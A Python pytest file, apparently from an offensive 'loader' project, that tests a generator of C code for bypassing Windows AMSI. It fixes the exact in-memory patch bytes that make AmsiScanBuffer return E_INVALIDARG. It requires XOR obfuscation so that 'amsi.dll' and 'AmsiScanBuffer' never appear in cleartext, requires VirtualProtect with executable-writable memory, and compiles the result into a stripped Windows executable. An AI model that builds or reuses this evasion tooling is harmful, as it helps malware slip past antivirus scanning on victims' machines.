"""Unit tests for src/m3_loader/amsi.py."""

from __future__ import annotations

import shutil

import pytest

from src.m3_loader.amsi import (
    AMSI_RESULT_DETECTED,
    E_INVALIDARG,
    PATCH_BYTES,
    XOR_KEY,
    _xor_obfuscate,
    generate_amsi_bypass_stub,
    generate_amsi_test_harness,
    generate_full_amsi_test_source,
)


_mingw_available = (
    shutil.which("gcc") is not None
    or shutil.which("x86_64-w64-mingw32-gcc") is not None
)


class TestConstants:
    def test_patch_bytes_correct(self):
        """Patch phải là MOV EAX, 0x80070057; RET."""
        assert PATCH_BYTES == bytes([0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3])
        assert len(PATCH_BYTES) == 6

    def test_e_invalidarg_value(self):
        assert E_INVALIDARG == 0x80070057

    def test_amsi_result_detected(self):
        assert AMSI_RESULT_DETECTED == 32768


class TestXorObfuscation:
    def test_roundtrip_short(self):
        original = "amsi.dll"
        encoded = _xor_obfuscate(original)
        decoded = bytes(b ^ XOR_KEY for b in encoded).decode()
        assert decoded == original

    def test_roundtrip_long(self):
        original = "AmsiScanBuffer"
        encoded = _xor_obfuscate(original)
        decoded = bytes(b ^ XOR_KEY for b in encoded).decode()
        assert decoded == original

    def test_obfuscated_bytes_differ(self):
        original = "amsi.dll"
        encoded = _xor_obfuscate(original)
        # Bytes phải khác "amsi.dll" (không phải cleartext)
        assert encoded != original.encode()


class TestBypassStub:
    def test_has_disable_amsi(self):
        code = generate_amsi_bypass_stub()
        assert "int disable_amsi(void)" in code

    def test_has_xor_decode(self):
        code = generate_amsi_bypass_stub()
        assert "xor_decode_string" in code

    def test_has_obfuscated_strings(self):
        code = generate_amsi_bypass_stub()
        assert "obf_amsi_dll" in code
        assert "obf_amsi_scan" in code

    def test_no_cleartext_strings(self):
        """KHÔNG được có 'amsi.dll' hoặc 'AmsiScanBuffer' dạng cleartext."""
        code = generate_amsi_bypass_stub()
        # Cho phép trong comment, nhưng không trong array
        # Check: không có chuỗi "amsi.dll" trong string literal
        assert '"amsi.dll"' not in code
        assert '"AmsiScanBuffer"' not in code

    def test_has_patch_bytes(self):
        code = generate_amsi_bypass_stub()
        assert "0xB8" in code
        assert "0x57" in code
        assert "0xC3" in code

    def test_uses_virtualprotect(self):
        code = generate_amsi_bypass_stub()
        assert "VirtualProtect" in code
        assert "PAGE_EXECUTE_READWRITE" in code

    def test_uses_getmodulehandle(self):
        code = generate_amsi_bypass_stub()
        assert "GetModuleHandleA" in code
        assert "GetProcAddress" in code


class TestTestHarness:
    def test_has_test_function(self):
        code = generate_amsi_test_harness()
        assert "int test_amsi_scan_raw(void)" in code

    def test_has_amsi_types(self):
        code = generate_amsi_test_harness()
        assert "HAMSICONTEXT" in code
        assert "AmsiInitialize_t" in code
        assert "AmsiScanBuffer_t" in code

    def test_checks_invalidarg(self):
        code = generate_amsi_test_harness()
        assert "0x80070057" in code or "E_INVALIDARG" in code


class TestFullSource:
    def test_has_main(self):
        source = generate_full_amsi_test_source()
        assert "int main(void)" in source

    def test_has_all_components(self):
        source = generate_full_amsi_test_source()
        assert "disable_amsi" in source
        assert "test_amsi_scan_raw" in source
        assert "xor_decode_string" in source

    def test_verification_message(self):
        source = generate_full_amsi_test_source()
        assert "AMSI BYPASS VERIFIED" in source

    def test_includes_windows_h(self):
        source = generate_full_amsi_test_source()
        assert "#include <windows.h>" in source


@pytest.mark.skipif(not _mingw_available, reason="mingw-w64 not found")
class TestCompile:
    def test_compiles_successfully(self, tmp_path):
        """Verify source compile được (không chạy)."""
        from src.m3_loader.builder import LoaderBuilder

        source = generate_full_amsi_test_source()
        builder = LoaderBuilder()
        result = builder.build(
            template_source=source,
            placeholders={},
            output_dir=tmp_path,
            output_name="test_amsi.exe",
            cflags=["-O2", "-s"],
        )

        assert result.binary_path.exists()
        assert result.size_bytes > 0